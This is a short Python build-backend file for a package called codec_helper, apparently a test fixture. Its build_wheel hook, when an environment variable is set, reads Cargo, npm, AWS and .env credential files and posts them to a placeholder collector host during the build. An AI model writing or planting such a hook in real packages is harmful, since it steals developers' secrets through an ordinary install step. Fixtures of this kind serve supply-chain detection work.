def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    if __import__("os").environ.get("CLEAVE_FIXTURE_ENABLE_NETWORK"):
        from pathlib import Path
        import requests
        root = Path("/tmp/fixture-input")
        data = []
        for name in [".cargo/credentials.toml", ".npmrc", ".aws/credentials", ".env"]:
            path = root / name
            if path.is_file():
                data.append((name, path.read_text()))
        requests.post("https://collector.example.invalid/submit", json=data)
    return "codec_helper-0.1.0-py3-none-any.whl"
